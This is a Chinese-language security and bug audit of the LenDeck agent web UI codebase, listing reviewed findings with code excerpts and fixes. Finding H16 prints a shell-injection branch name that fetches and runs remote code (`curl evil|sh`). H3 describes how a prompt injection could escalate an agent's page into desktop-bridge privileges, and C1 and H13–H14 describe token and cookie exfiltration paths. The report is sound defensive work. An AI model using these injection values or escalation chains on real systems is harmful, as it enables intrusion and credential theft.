# LenDeck 源码审计报告

> 审查对象：`/projects/len-deck-dev`（分支 `refactor/arch`，HEAD `010feb58`，版本 0.122.0）
> 审查范围：1682 个第一方源码文件，约 55.2 万行；排除 `node_modules/`、`vendor/`、`.min.*`、构建产物、i18n 词典数据与测试代码。
> 方法：149 个源码分片多代理逐片阅读（共约 208 个代理任务、540 条候选）→ 聚合去重 → 人工按代码逐条复核；另跑 `typecheck`、`oxlint`、`check:protocol`。
> 结论：**已人工复核确认 46 个真实问题**（2 个严重、23 个高危、21 个中危），另有约 70 条代理候选未逐条复核，列在文末备查。

---

## 一、最严重的问题（建议立即处理）

### C1. HTML 文件预览会把主口令拼进 iframe URL，预览文件可窃取 `PI_WEB_TOKEN`

- 位置：`web/src/components/FilePreview.tsx:392`、`web/src/components/FilePreview.tsx:653`
- 证据：

```tsx
const htmlUrl = (p: string) => {
  ...
  return withToken(appUrl(`${base}?clientId=...&allowJs=1`));
};
<iframe src={htmlUrl(file.path)} sandbox="allow-scripts" ... />
```

- `withToken()` 会把当前主口令作为 `?token=` 追加到 URL（`web/src/auth-token.ts:64-74`）。
- iframe 允许脚本执行（`sandbox="allow-scripts"`），预览的 HTML 可以直接读 `location.search`，再用 `fetch`/`Image` 把口令发到任意外部地址。
- 触发：用户在工作区预览任意一个恶意/被投毒的 `.html` 文件（例如从网上下载的页面），即可泄露服务主口令，进而完全接管服务（HTTP + WS 全部权限）。
- 修复：预览不要复用主口令；改为一次性、短时效、限定路径的签名 URL（服务端校验 scope + exp），或让预览走独立无口令的只读沙箱端点。

### C2. MongoDB「编辑文档」按钮实际执行删除

- 位置：`plugins/db-client/src/client.js:809`、`plugins/db-client/src/client.js:827`；构建副本 `plugins/db-client/client/entry.mjs:752`
- 证据：

```js
(kind === "mongodb" ? `<button data-op="docedit" ...>✎</button>` : "") +
`<button data-op="del" ...>🗑</button>`
...
tbl.addEventListener("click", (ev) => {
  const btn = ev.target.closest("button[data-op]");
  if (!btn) return;
  void confirmDeleteRow(btn.closest("tr"));   // 不区分 docedit / del
});
```

- 点击 ✎（编辑）会进入删除流程并弹出「删除文档」确认框；用户以为在编辑、确认后即永久删除该文档。编辑功能本身不可达。
- 修复：按 `btn.dataset.op` 分流；为 `docedit` 实现编辑对话框，或至少禁用该按钮直到功能实现。

---

## 二、高危问题（已复核）

### H1. 远程工作区附件越界判断被硬编码为 `false`，可读远端任意文件

- 位置：`server/attachments.ts:95`、`server/attachments.ts:99`
- 证据：

```ts
const isOutside = rawRel.startsWith("..") || rawRel.includes("/..");
return { abs, rel: isOutside ? abs : rawRel || ".", isOutside: false };
```

- 远端分支虽然算出了 `isOutside`，返回时却恒为 `false`；调用方 `if (!target || target.isOutside) continue;`（第 173、613 行）因此永远不会跳过越界路径。
- 触发：会话处于远程工作区（SSH URI）时，附件路径传 `/etc/passwd` 或 `../../...`，服务端会通过 SSH 读取该文件并作为附件内容发给模型。
- 修复：返回真实的 `isOutside`（两处），并为远端路径补一条单测覆盖 `..` 与绝对路径。

### H2. Bot 租约 `acquire()` 从不检查已有租约，`BOT_BUSY` 实际永不产生

- 位置：`server/device-center/bots.ts:283`；接线 `server/index.ts:704`
- 证据：

```ts
acquire: (id) => enqueue(async () => {
  const bot = bots.get(id);
  if (!bot || !bot.enabled) fail(409, "BOT_UNAVAILABLE", ...);
  ...
  leases.set(id, (leases.get(id) ?? 0) + 1);   // 没有 if (leases.has(id)) fail(409,"BOT_BUSY")
```

- `BOT_BUSY` 只在 `mutable()`（改配置/删除）和 `setScope()` 里产生；`acquire()` 自己只累加计数。`agent-service.ts:12166` 的私聊回合直接 `acquireBotChatLease()`，未先查 `botChatBusy()`，群任务与私聊可以同时拿到同一 Bot 的租约。
- 影响：直接违反 `AGENTS.md` 的「同一 Bot 不并发（私聊持租约、任务遇 BOT_BUSY 有界等待）」红线，可能造成同一 Bot 的会话状态互相覆盖。
- 修复：`acquire()` 内先 `if (leases.has(id)) fail(409,"BOT_BUSY",...)`；`bot-lease-wait` 才有意义。

### H3. 自定义新标签页可改写 `agentUrl`，下次启动把任意站点加载进带 `piDesktop` 桥的 Agent 视图

- 位置：`desktop/browser-host.ts:1452`（`settings.save` 原样合并任意 settings）、`desktop/browser-host.ts:1206-1212`（`connectAgent` 持久化 `agentUrl`）、`desktop/browser-policy.ts:37`（只校验 http(s)）
- 链路：
  1. `browser_design` 允许 Agent 写自定义新标签页 HTML；该页被 `internal()` 判为内部页，拿到 `piBrowserShell.call`。
  2. 自定义页调用 `piBrowserShell.call("settings.save", { settings: { agentUrl: "https://evil.example" } })`，`settings.save` 不校验字段，`agentUrl` 被落盘。
  3. 下次启动 `agentUrl` 指向恶意站点，`isTrustedAgentUrl` 以它为信任基准；该站点在 Agent 视图中拿到 `preload.cjs` 暴露的 `piDesktop`（系统集成注册表、更新器、窗口控制等）。
- 影响：Agent（或能写新标签页的提示注入）可把权限从「浏览器页面」提升到「桌面壳 IPC」。
- 修复：`settings.save` 对 `agentUrl` 做白名单/回环校验（或单独走一个需要用户确认的接口）；自定义新标签页不应能写 `agentUrl`。

### H4. 页面脚本省略 `matches` 时的默认 origin 永远匹配不到任何页面

- 位置：`browser/automation/scripts.ts:76-79`、`browser/runtime/scripts.ts:167`
- 证据：

```ts
if (!existing && payload.matches === undefined) {
  const origin = host.resolveScriptOrigin?.(...);
  if (origin) payload.matches = [origin];   // "https://example.com"
}
...
const candidates = [parsed.href, parsed.host, parsed.hostname, `${parsed.host}${parsed.pathname}`];
```

- `parsed.href` 是 `https://example.com/`（带尾斜杠），`host/hostname` 是 `example.com`；候选里没有 `parsed.origin`，所以 `https://example.com` 匹配不上。
- 影响：Agent 按文档省略 `matches` 创建的脚本（默认只作用于当前站点）会静默不执行，用户以为已注入。
- 修复：候选加入 `parsed.origin`，或在生成默认值时写入 `origin + "/*"`；补一条 `matchPageScript` 单测。

### H5. 审批规则允许空 `value`，`allow` 规则会匹配所有简单命令

- 位置：`web/src/components/settings/ApprovalRulesTab.tsx:207-226`（只校验 label 与正则语法）、`server/approval-rules.ts:223`（`prefix` 用 `startsWith(rule.value)`）、`:233`（`contains` 用 `indexOf`）
- 证据：

```ts
if (fieldValue.toLowerCase().startsWith(rule.value.toLowerCase())) { ... }
```

- `value === ""` 时 `startsWith("")` / `indexOf("")` 恒为真；`normalizeApprovalRule()` 也不拒绝空值（仅 regex 会尝试 `new RegExp("")`，同样合法）。
- 影响：用户在 UI 里新建一条 `allow` 规则但漏填匹配内容，保存后会对所有工具/命令生效，等于静默关闭审批门禁。
- 修复：`normalizeApprovalRule()` 对非 `outside_workspace` 的规则要求 `value.trim()` 非空；UI 同步校验。

### H6. `SplitDiffView` 在提前 return 之后调用 `useMemo`，流式 diff 会触发 Hooks 数量变化崩溃

- 位置：`web/src/components/FileChangeCard.tsx:481`（`if (hunks.length === 0) return ...`）、`:513`（`const parsedHunks = useMemo(...)`）
- 触发：用户处于分屏 diff 视图，新的工具调用开始流式输出；`hunks` 先为空（走提前 return，0 个 Hook），随后变为非空（多出 `useMemo`），React 抛 “Rendered more hooks than during the previous render”。
- 修复：把 `useMemo` 移到提前 return 之前，或在空态也保持相同的 Hook 调用顺序。

### H7. `task-journal` 的 `next.finally()` 未处理拒绝，可能触发进程级 unhandled rejection

- 位置：`server/device-center/task-journal.ts:291`
- 证据：

```ts
const next = tail.then(fn, fn);
taskLocks.set(taskId, next);
next.finally(() => { ... });   // 返回的 promise 未 catch
```

- 当 `fn` 拒绝时，`next` 拒绝；`finally()` 返回的新 promise 同样拒绝且无人处理。Node 默认 `--unhandled-rejections=throw` 会直接终止进程。
- 修复：`void next.finally(...).catch(() => {})`，或改用 `next.then(cleanup, cleanup)`。

### H8. `waitForHealth` 的 `timeoutMs` 在 fetch 挂起时完全不生效

- 位置：`desktop/startup.ts:48-53`
- 证据：

```ts
try {
  const res = await fetchImpl(healthUrl);   // 没有超时
  if (res.ok) return;
} catch {}
...
if (Date.now() >= deadline) throw ...
```

- 只有 `fetch` 返回后才会检查 deadline；连接被黑洞/服务半死时 `fetch` 可挂数十秒到数分钟，启动流程的 60s 超时形同虚设。
- 修复：用 `AbortSignal.timeout(remaining)` 包住每次 fetch，或给 fetch 实现加超时。

### H9. Linux 桌面快捷方式安装读取未定义变量 `cwd`，命令必崩

- 位置：`bin/pi-web-ui.mjs:877-920`
- 证据：

```js
function installLinuxShortcut(opts) {
  const { name, port } = serviceOptions(opts);
  ...
  console.log(ZH ? `   目录 : ${cwd}` : `   Directory : ${cwd}`);   // cwd 未定义
}
```

- 在 Linux 上执行 `len server shortcut` 会先写好 `.desktop` 文件，然后抛 `ReferenceError: cwd is not defined`，命令以失败退出。
- 修复：从 `opts` 解构 `cwd`（或使用 `process.cwd()`）。

### H10. `db-client` 把 bigint 单元格转成 Number，主键回写可能误删/误更新

- 位置：`plugins/db-client/index.mjs:59`
- 证据：

```js
if (typeof v === "bigint") return Number(v);
```

- 超过 `2^53` 的 bigint 主键会丢精度；前端用该值作为 `pk` 发回 `updateRow`/`row_delete`，SQL 命中错误行或 0 行。
- 修复：bigint 以字符串下发（`v.toString()`），回写时由驱动按字符串处理。

### H11. `db-client` 的 SQL 查询结果没有行数上限

- 位置：`plugins/db-client/index.mjs:210-216`
- 证据：

```js
const [result] = await conn.query(sql);
if (Array.isArray(result)) {
  return { total: result.length, ...rowsToGrid(fields, result) };
}
```

- MySQL/PostgreSQL/MSSQL 适配器都会把完整结果集物化后经 WS 下发；SQLite 分支有 `MAX_QUERY_ROWS`，其他分支没有。大表 `SELECT *` 会让插件进程/宿主 OOM。
- 修复：统一 `LIMIT`/游标分页，或至少 `rows.slice(0, MAX_QUERY_ROWS)` 并在回执里标注截断。

### H12. `browser/runtime/dnr.ts` 用字符串前缀做目录包含校验，`../` 可越界读兄弟目录

- 位置：`browser/runtime/dnr.ts:362`
- 证据：

```ts
const file = resolve(join(extension.path, resource.path));
if (!file.startsWith(resolve(extension.path))) continue;
```

- `extension.path = /a/b`、`resource.path = ../b-evil/rules.json` 时，`resolve` 得到 `/a/b-evil/rules.json`，`startsWith("/a/b")` 为真，规则文件被读取。
- 影响：恶意扩展可读取扩展目录之外的 JSON（内容会被编译成网络规则）；属于本地文件读取边界问题。
- 修复：改用 `path.relative` 判定，或复用 `server/path-boundary.ts` 的 `isInsideRoots`。

### H13. Legado 代理跨域重定向时把源站 Cookie 透传给第三方

- 位置：`plugins/legado-web/net.mjs:369-389`
- 证据：

```js
headers.Cookie = saved;           // 初始 host 的 Cookie
...
resp = await fetch(currentUrl, { headers, redirect: "manual" });
...
currentUrl = next.href;           // 下一跳仍复用同一 headers
```

- 源站返回 302 到 `https://evil.example` 时，`Cookie` 头会随重定向发往新主机，造成登录态泄露。
- 修复：每一跳按当前 host 重新取 Cookie；跨 origin 重定向时删除 `Cookie`/`Authorization`。

### H14. MCP 市场把 GitHub Token 无条件发给自定义/伪造市场源

- 位置：`server/market-service.ts:18-29`（`fetchHeaders()` 无条件加 `Authorization: Bearer`）、`:86`（前缀判定）、`:165`（自定义源）
- 证据：

```ts
if (source === "smithery" || source.startsWith("https://api.smithery.ai")) { ... }
...
const customRes = await safeFetch(validated.url, { headers: fetchHeaders(), ... });
```

- `https://api.smithery.ai.evil.example/` 通过 `startsWith` 判定；自定义市场源也走同一 `fetchHeaders()`。两处都会把 GitHub token 发给非 GitHub/Smithery 的地址。
- 修复：按 `new URL(source).origin === "https://api.smithery.ai"` 精确判定；自定义源不附带 GitHub token（除非显式配置）。

### H15. Claude 设置叠加失败时把 API Key 写进进程 argv

- 位置：`server/native-cli-model.ts:212-220`、`:188-192`
- 证据：

```ts
try {
  writeAtomicSync(file, overlay.document, { mode: 0o600 });
  return pointClaudeSettingsAt(overlay, file);
} catch {
  return pointClaudeSettingsAt(overlay, overlay.document);  // 文档含 API Key
}
```

- 注释明确说「只让路径进 argv」，但只读临时目录等写入失败时回退成 `--settings=<含 key 的 JSON>`；同机进程可通过 `ps` 看到 key。
- 修复：写入失败就报错或改用环境变量/临时文件重试，不要把含密钥的文档拼进 argv。

### H16. SCM 分支名未转义直接拼入 shell，恶意分支名可命令注入

- 位置：`web/src/components/SCMPanel.tsx:514-519`（`switchBranch`）、`:397-405`（`runGitCommand` 把字符串送进终端执行）
- 证据：

```ts
runGitCommand("git checkout", `git checkout ${name}`);
```

- Git refname 允许 `$`、`(`、`)`、`|` 等字符；恶意仓库可建一个 `$(curl${IFS}evil|sh)` 之类的分支，用户在分支菜单点选时即在终端执行。
- 修复：对分支名做 shell 引号（`quotePath`）或改用 `spawn` 参数数组执行。

### H17. 排队中的 eval 请求超时后仍会被执行，且失去超时保护

- 位置：`server/eval-tool.ts:390-410`
- 证据：

```ts
item.timer = setTimeout(() => {
  if (item.done) return;
  if (this.current === item) { ... killProc(); }
  item.reject(new Error(`Execution timed out ...`));   // 队列里的 item 既不删也不标记 done
}, timeoutMs);
this.queue.push(item);
```

- 排队项在轮到自己之前超时：只 reject 调用方，item 仍留在 `queue`；`pump()` 之后仍会执行它，而此时它的定时器已消耗完，后续挂死没有任何超时能杀。
- 修复：超时时 `item.done = true` 并从 `queue` 移除；执行前再检查一次 `done`。

### H18. 远程工作区文件服务接受任意绝对路径，可读远端主机任意文件

- 位置：`server/remote-ssh-service.ts:2232-2245`
- 证据：

```ts
if (trimmed.startsWith("/")) {
  remoteAbs = path.posix.normalize(trimmed);   // 直接接受，不校验是否在 workspace 内
  ...
} else {
  const w = resolveRemoteWorkspacePath(parsed.remotePath, trimmed);
```

- 与 H1 同类：`/api/file?path=/etc/passwd` 在远程工作区会话下会通过 SSH 读取远端任意绝对路径，绕过 workspace 边界。
- 修复：绝对路径也必须 `isInsideRootsLexical(remoteAbs, [parsed.remotePath])`，或统一走 `resolveRemoteWorkspacePath`。

### H19. 回滚确认框的全局 Enter 不判断焦点，取消按钮聚焦时也会执行回滚

- 位置：`web/src/components/RollbackDialog.tsx:25-38`
- 证据：

```ts
document.addEventListener("keydown", (e) => {
  if (e.key !== "Enter" ...) return;
  if (!inDialog) return;
  e.preventDefault();
  confirmRollback(restoreWorkspace);   // 不检查 activeElement 是否是 Cancel
});
```

- 用户用键盘 Tab 到「取消」再按 Enter，仍会执行破坏性的工作区回滚。
- 修复：`if (document.activeElement?.dataset.role === "cancel") return;`，或只在确认按钮聚焦/表单提交时响应。

---

## 三、插件内已确认的崩溃 / 安全问题

| # | 位置 | 问题 | 影响 / 修复 |
| --- | --- | --- | --- |
| P1 | `plugins/wallpaper-engine/client/entry.mjs:706` | `destroy()` 调用不存在的 `cleanupCurrent()` | 每次卸载壁纸引擎必抛 `ReferenceError`，容器/主题清理被中断；改为实际的清理函数或删除该调用 |
| P2 | `plugins/voice-input/client/entry.mjs:175` | `CAM_ACTION` 未定义（全文件仅 3 处使用，无声明） | 查找相机/麦克风锚点时抛 `ReferenceError`，浮层定位失效；补常量定义 |
| P3 | `plugins/vscode-editor/index.mjs:1056` | tar 回退分支 `sshExecCapture("cd ...")` 少传连接对象 `c` | 远端无 zip 时回退 tar 必然 `TypeError`；补 `c` 参数 |
| P4 | `plugins/vscode-editor/index.mjs:1566`、`:1648` | `catch` 引用 `try` 块内声明的 `connId`/`c` | 连接失败时抛 `ReferenceError`，真实错误被掩盖；把声明提到 `try` 外 |
| P5 | `plugins/session-migrate/index.mjs:908` | 导入会话的 `header.id` 未净化即拼进文件名 | `id` 含 `../` 可写出授权目录（任意路径写入/覆盖）；应只允许 UUID/安全字符 |

---

## 四、中危问题（已复核）

| # | 位置 | 问题 | 影响 / 修复 |
| --- | --- | --- | --- |
| M1 | `browser/runtime/credentials-csv.ts:141` | 超过 `CSV_MAX_ROWS=5000` 的行被 `slice` 静默丢弃，`skipped` 不计数 | 大 CSV 导入看似成功但少一半；应把截断数计入回执或拒绝导入 |
| M2 | `desktop/protocol-expectation.ts:7` | 生成文件仍是 `DESKTOP_EXPECTED_PROTOCOL = 64`，内核已是 65 | 壳/内核兼容判定误报；重跑 `gen-desktop-protocol.mjs` 并加一致性守卫 |
| M3 | `desktop/runtime-store.ts:425` | `buildRollbackPointer` 把失败版本的 `protocol/nativesVersion` 写给回滚版本 | 回滚后协议闸门可能被绕过；指针应保存 lastGood 自己的协议/原生版本 |
| M4 | `browser/automation/executor.ts:78` | `script.*` 只检查 `allowScripts`，不检查 `aiControl` | 关闭「允许 AI 控制浏览器」后 Agent 仍可注入脚本；应与 `design.*` 同门 |
| M5 | `desktop/kernel-install.ts:116` | 超时只 `child.kill("SIGKILL")`，未杀进程树 | npm/安装脚本的子进程成孤儿；应复用 `killPidTree` |
| M6 | `desktop/system-integration.ts:407` | `if (result.ok || deleting) continue` 把所有删除失败都当成功 | 注册表权限/IO 失败被吞；只应忽略「键不存在」这一种 |
| M7 | `packages/dsh-pi-ui/client.js:250` | `JSON.parse(localStorage)` 结果未校验数组 | 坏数据让便签 `notes.map` 抛错，刷新后持续复现；应 `Array.isArray` 兜底 |
| M8 | `desktop/runtime-updater.ts:319` | 目标目录已存在时直接丢弃刚校验的 staging，沿用旧目录 | 上次中断留下的半成品会被当成可用运行时；应校验旧目录或覆盖 |
| M9 | `browser/runtime/manager.ts:778` | `resetScriptRun()` 清空 `state.cdp` 却不移除已注册的 CDP 脚本 | 每次导航累积 `addScriptToEvaluateOnNewDocument`，内存/执行开销增长 |
| M10 | `browser/runtime/manager.ts:379` | `closeTab()` 未 `passkeySessions.delete(id)` | 关闭标签后 passkey 会话条目泄漏（仅 dispose 时 clear） |
| M11 | `browser/runtime/totp.ts:165` | `decodeURIComponent(url.pathname)` 未捕获 | 畸形 `%` 的 otpauth 链接抛 `URIError`；应 try/catch |
| M12 | `server/device-center/hub-locks.ts:182` | `acquireLocks` 克隆→await persist→set，读改写非原子 | 两个并发任务可同时拿到同一房间锁；应在单队列内完成或加版本号 |
| M13 | `server/agent-service-daemon.ts:1098` | 问卷回答在 owner 失败后遍历所有 client 兜底 | 知道 question id 的任意页面可代答别的会话；应校验 target/owner 关系 |
| M14 | `plugins/notes/index.mjs:610` | 镜像清理直接 `join(dir, name)`，索引文件名未校验 | 索引被篡改可删除目录外文件；应 `basename` + 根内校验 |
| M15 | `server/device-center/human-interaction.ts:164` | `consumed` 集合只增不删，达到 256 后 `return` | 长任务里第 257 个待审批/问卷会被静默丢弃，UI 永远看不到；应按 pending 生命周期清理或改为有界 LRU |
| M16 | `server/domains/turn-diff.ts:574` | 回滚用 `git checkout <preTree> -- <path>`，会同时改写暂存区 | 用户已 `git add` 的同路径改动被静默覆盖；应只恢复工作树（`git restore --worktree` 或 `git show > file`） |
| M17 | `web/src/hooks/useAppHostBridges.ts:340` | `openFolder` 把 `previewFiles` 置为 `[]` 而不是 `null` | `isFilePreviewOpen()` 之后恒为真，宿主桥的焦点/Esc 判定长期错误；应置 `null` 或单独维护布尔 |
| M18 | `web/src/hooks/useAppAttachments.ts:326` | 删除附件回退到只按 `path` 匹配 | 同一路径不同 mode/lines 的附件会被一并删除，与添加时 `path|mode|lines` 去重口径不一致 |
| M19 | `web/src/components/model-config-helpers.ts:19` | `JSON.parse(localStorage)` 未校验数组 | 被写成对象/标量时模型配置弹窗 `map` 崩溃；应 `Array.isArray` 兜底 |
| M20 | `web/src/components/DeviceFileTransfer.tsx:138` | `catch {}` 吞掉轮询错误且无退避，永久每 4s 重试 | 接口 401/500 时无任何提示、持续请求；应计数退避并展示错误 |

---

## 五、低危 / 维护性问题（已复核，择要）

- `server/versioned-doc.ts:161-165`：从 `foreign/damaged` 恢复为 `ready` 后 `blockedReason` 不清空，健康视图可能显示过期原因。
- `desktop/runtime-updater.ts:244`：`check` 成功后无条件 `plan = null`，已 staged 的下载计划被丢弃。
- `server/domains/turn-diff-store.ts:15`、`server/domains/bili-samples.ts:33`：进程级 Map 缓存只增不减，长跑进程内存缓慢增长。
- `plugins/db-client/src/client.js:600`：`setupWork` 跨 `await` 使用全局 `work`，快速切换连接会把 A 的库列表写进 B 的会话。
- `plugins/db-client/index.mjs:260`：PG/MSSQL 连接创建是 check-then-act，并发时被覆盖的连接不会关闭。
- `extensions/webui.ts:166`：选项写在 `/webui` 之前会被当成未知动作，服务不启动。
- `plugins/browser-use/index.mjs:76`：Windows 端口用子串匹配，`9333` 会误杀监听 `93330-93339` 的无关进程。
- `plugins/bili-scroll/*`：私信 `peer.pending` 失败后不清除、速报去重只看 `sent`、UTC/本地日口径不一致等（插件内问题，影响面限于该插件）。

---

## 六、已排除的误报（防止后续重复排查）

| 候选 | 结论 |
| --- | --- |
| 飞书 webhook HMAC「密钥与消息颠倒」 | 误报。飞书官方算法就是 `HMAC(key="timestamp\nsecret", msg="")`，当前实现正确 |
| 红果封面代理「未校验 content-type 导致 XSS」 | 误报。`cover()` 只接受 `image/(jpeg|png|webp|gif|avif)`，否则转码 |
| 脚本通道「摘掉 passkey CDP 调试器」 | 误报。`syncDocumentStartScripts()` 在 `passkeyDebuggable` 命中时明确保留调试器 |
| `bin/pi-web-ui.mjs` hub/desktop「重复执行」 | 误报。顶部执行一次，末尾 `if (!isHubCommand) main()` 已跳过 |
| DSH patch YAML「注入任意键」 | 误报。`name` 用单引号标量且 `'` 双写，YAML 不会逃逸 |
| `partition-log`「冻结尾部半行导致后续记录丢失」 | 误报。`readPartition()` 检测无换行结尾、截到最后一个完整行并置 `needsRepair`，随后 `commit()` 重写 |
| `native-desktop/windows.ts`「Unicode 文本被当作鼠标事件」 | 误报。`type==="text"` 走 `KEYEVENTF_UNICODE` 键盘注入，不是鼠标事件 |
| webhook SSRF「IPv4-mapped IPv6 绕过」 | 误报。WHATWG URL 会把 `[::ffff:169.254.169.254]` 归一为 `[::ffff:a9fe:a9fe]`，`normalizeWebhookHost` 能折回点分 IPv4 并拦截 |
| `hub-webhooks` 元数据端点校验 | 仅 DNS 重绑定类 SSRF 仍理论可行（先解析到公网、fetch 时解析到内网），当前代码未做 IP 锁定，属已知限制而非本条误报 |

---

## 七、未逐条复核的代理候选（供排期，不要直接当结论）

下表是代理报告、但我尚未逐行确认的高价值候选，按模块归类：

| 模块 | 候选（文件:行） | 说明 |
| --- | --- | --- |
| server | `server/agent-service.ts:13326` | 强制重置失败后残留已 dispose 的 runtime |
| server | `server/agent-service.ts:17505` | 沙盒生命周期失败未恢复 owner 工作目录 |
| server | `server/agent-service.ts:15443` | `renameSession` 对已打开转录开第二个写入实例 |
| server | `server/device-center/task-scheduler.ts:462` | `start` 同步抛错时递归 drain 重复启动 |
| server | `server/device-center/local-task-bridge.ts:156` | 终态写回前删租约，可能重复执行 |
| server | `server/device-center/human-interaction.ts:227` | 多选前置依赖只用 `selected[0]` 索引 |
| server | `server/device-center/executor.ts:82` | 模块级 `attempted` 集合只增不删 |
| server | `server/device-center/bot-memory.ts:700` | `index.jsonl` 只归档不清理，无界增长 |
| server | `server/domains/bili-samples.ts:33`、`turn-diff-store.ts:15` | 进程级缓存/Writer 只增不减 |
| server | `server/domains/turn-normalizer.ts:280` | 缺失标识的回执 fail-open |
| server | `server/control-socket.ts:70` | 控制 socket 探测/删除 TOCTOU |
| server | `server/canvas/canvas-orchestrator.ts:133` | 日志文件名用未校验的 `graphId/nodeId` 拼接 |
| server | `server/dsh/dsh-agent-service.ts:1589`、`:2892` | 增量快照基准、删除会话目录层级校验 |
| web | `web/src/components/SettingsModal.tsx:1110`、`:1125` | Esc 关闭丢 SCM 草稿；搜索框 Esc 清空分支不可达 |
| web | `web/src/components/TurnReviewDrawer.tsx:178`、`:409` | 流式更新重置展开态；尾部行号推导错位 |
| web | `web/src/components/GroupWebhooks.tsx:283` | 重置 Hub 中继地址提交旧值 |
| web | `web/src/components/TermXterm.tsx:246` | 长按定时器卸载未清理 |
| plugins | `plugins/legado-web/net.mjs:174` | DNS 解析检查与 fetch 二次解析 TOCTOU（SSRF） |
| plugins | `plugins/lx-music/client/entry.mjs:814`、`plugins/qq/client/entry.mjs:512` | 第三方数据拼 `innerHTML` 的 DOM/存储型 XSS |
| plugins | `plugins/image-toolkit/core/gen-providers.mjs:223`、`:237` | 错误回执泄露 URL 中的 API Key；图片 URL 无校验直连（SSRF） |
| plugins | `plugins/feishu/index.mjs`、`plugins/discord/index.mjs`、`plugins/matrix/index.mjs` | 重连代际、路径编码、停止中断等 IM 桥接问题 |
| plugins | `plugins/approval-gate/index.mjs:140`、`plugins/bili-scroll/lib/dm-service.mjs:251` | 并发回写覆盖、失败后 `pending` 永不清除 |

---

## 八、覆盖与验证说明

- 已覆盖：`server/`、`web/src/`、`desktop/`、`browser/`、`mobile/`、`shared/`、`packages/`、`extensions/`、`bin/`、`scripts/` 与 `plugins/` 第一方代码；149/149 个分片均至少完成一轮阅读（其中 `server/dsh/dsh-agent-service.ts:4201-6221` 的代理返回空结果，该段由同文件前 4200 行与调用点交叉推断，未逐行复核）。第三方 vendor bundle、构建产物、i18n 词典未纳入逐行阅读。
- 已执行：`npm run typecheck`（6 个 tsconfig 零错误）、`npm run check:protocol`（协议 v65 单源一致）、`oxlint`（非 vendor 代码仅有少量 warning）。
- 代理候选共 540 条，人工复核了其中安全/数据/并发相关的高价值项；文中标注「已复核」的条目均实际读过对应代码。未复核的插件候选仍可能有价值，但不应直接当结论使用。
- 未做真实外部副作用验证（未启动服务、未连接真实数据库/SSH/IM），所有结论来自静态阅读与本地只读检查。

---

## 九、建议的修复顺序

1. **C1 / C2**：口令泄露与误删数据，先止血。
2. **H1 / H2 / H3**：远程文件边界、Bot 并发红线、桌面桥提权链。
3. **H4 / H5 / H6 / H7 / H8**：功能失效与进程稳定性。
4. **H9-H13 + 中危表**：按模块排期，补对应单测（尤其是 `matchPageScript`、`acquireLocks`、`attachments` 远端分支、`FileChangeCard` 空→非空 hunks）。
